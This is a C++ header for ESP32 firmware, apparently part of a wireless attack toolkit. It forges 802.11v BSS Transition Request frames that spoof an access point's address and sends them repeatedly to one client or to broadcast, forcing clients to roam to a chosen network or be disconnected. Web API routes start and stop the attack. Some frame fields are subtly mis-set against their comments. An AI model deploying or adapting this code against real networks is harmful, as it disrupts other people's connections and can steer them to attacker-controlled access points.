#pragma once
// roam_trigger.h — BSS Transition Management (802.11v) forced roaming trigger.
// Sends BSS Transition Request frames to clients, forcing roaming to a
// specified neighbor BSS or disconnection when no neighbor is provided.
// Prefix: rt_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool rt_running = false;
static TaskHandle_t rt_task = nullptr;
static volatile uint32_t rt_errors = 0;
static uint8_t rt_bssid[6];
static uint8_t rt_sta[6];
static uint8_t rt_target_bssid[6];
static uint8_t rt_ch = 0;
static uint32_t rt_sent = 0;
static bool rt_has_target = false;
static bool rt_disassoc_imminent = true;
static uint16_t rt_disassoc_timer = 100;  // 100 TBTTs
static uint8_t rt_validity_interval = 255;

static String rt_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// BSS Transition Request: WNM Action category (10), action 7
static size_t rt_build_bss_trans_req(uint8_t *buf, const uint8_t *dst, const uint8_t *src,
                                     uint8_t dialog_token) {
  uint8_t *p = buf;
  *p++ = 0xd4;
  *p++ = 0x00;  // action management
  *p++ = 0x3a;
  *p++ = 0x01;
  memcpy(p, dst, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;  // BSSID = src (AP)
  *p++ = 0x00;
  *p++ = 0x00;

  *p++ = 0x0a;  // category: WNM (Wireless Network Management)
  *p++ = 0x07;  // action: BSS Transition Management Request
  *p++ = dialog_token;

  // Request Mode byte
  uint8_t req_mode = 0;
  if (rt_disassoc_imminent)
    req_mode |= 0x04;  // Disassociation Imminent
  req_mode |= 0x08;    // BSS Termination Included = no, ESS Disassociation Imminent = no
  *p++ = req_mode;

  // Disassociation Timer (LE16) in TBTTs
  *p++ = (uint8_t)(rt_disassoc_timer & 0xff);
  *p++ = (uint8_t)(rt_disassoc_timer >> 8);

  // Validity Interval (1 byte)
  *p++ = rt_validity_interval;

  if (rt_has_target) {
    // Neighbor Report element (ID=52)
    *p++ = 52;  // element ID: Neighbor Report
    *p++ = 13;  // length
    memcpy(p, rt_target_bssid, 6);
    p += 6;
    // BSSID Info (4 bytes): reachability=3, security=1, key_scope=1, cap=0, mobility=0
    *p++ = 0x0f;
    *p++ = 0x00;
    *p++ = 0x00;
    *p++ = 0x00;
    *p++ = rt_ch;  // Operating Class (approximate)
    *p++ = rt_ch;  // Channel Number
    *p++ = 0x00;   // PHY Type
  }

  return (size_t)(p - buf);
}

static void rt_run(void *) {
  uint8_t frame[80];
  uint8_t token = 1;
  rt_errors = 0;

  while (rt_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    // Send to specific STA or broadcast
    const uint8_t *dst = (rt_sta[0] == 0xff && rt_sta[1] == 0xff)
                             ? (const uint8_t *)"\xff\xff\xff\xff\xff\xff"
                             : rt_sta;

    size_t n = rt_build_bss_trans_req(frame, dst, rt_bssid, token++);
    if (token == 0)
      token = 1;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
    if (err != ESP_OK)
      err = esp_wifi_80211_tx(WIFI_IF_STA, frame, n, false);

    if (err == ESP_OK)
      rt_sent++;
    else if (++rt_errors == 1)
      Serial.printf("[roam_trigger] TX: %s\n", esp_err_to_name(err));

    vTaskDelay(pdMS_TO_TICKS(100));  // roam triggers are low-rate
  }
  rt_task = nullptr;
  vTaskDelete(nullptr);
}

static bool rt_start(const String &q) {
  String bs = rt_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    rt_bssid[i] = (uint8_t)_b[i];

  String sta = rt_get(q, "sta");
  if (sta.length() == 17) {
    unsigned _s[6] = {0};
    sscanf(sta.c_str(), "%x:%x:%x:%x:%x:%x", &_s[0], &_s[1], &_s[2], &_s[3], &_s[4], &_s[5]);
    for (int i = 0; i < 6; i++)
      rt_sta[i] = (uint8_t)_s[i];
  } else {
    memset(rt_sta, 0xff, 6);
  }

  String tgt = rt_get(q, "target");
  rt_has_target = (tgt.length() == 17);
  if (rt_has_target) {
    unsigned _t[6] = {0};
    sscanf(tgt.c_str(), "%x:%x:%x:%x:%x:%x", &_t[0], &_t[1], &_t[2], &_t[3], &_t[4], &_t[5]);
    for (int i = 0; i < 6; i++)
      rt_target_bssid[i] = (uint8_t)_t[i];
  }

  String ch = rt_get(q, "ch");
  if (ch.length())
    rt_ch = ch.toInt();
  String di = rt_get(q, "disassoc_imminent");
  if (di.length())
    rt_disassoc_imminent = (di != "0");
  String dt = rt_get(q, "timer");
  if (dt.length())
    rt_disassoc_timer = (uint16_t)dt.toInt();

  if (rt_ch)
    esp_wifi_set_channel(rt_ch, WIFI_SECOND_CHAN_NONE);
  rt_sent = 0;
  rt_errors = 0;
  rt_running = true;
  xTaskCreate(rt_run, "roam_trigger", 4096, nullptr, 5, &rt_task);
  return true;
}

static void rt_stop() {
  rt_running = false;
}

static void rt_routes() {
  extern WebServer server;
  server.on("/api/roam_trigger/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("roam_trigger", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/roam_trigger/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("roam_trigger");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/roam_trigger/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(rt_running ? 1 : 0) + ",\"sent\":" + String(rt_sent) +
                    ",\"errors\":" + String(rt_errors) +
                    ",\"disassoc_imminent\":" + String(rt_disassoc_imminent ? 1 : 0) + "}");
  });
}
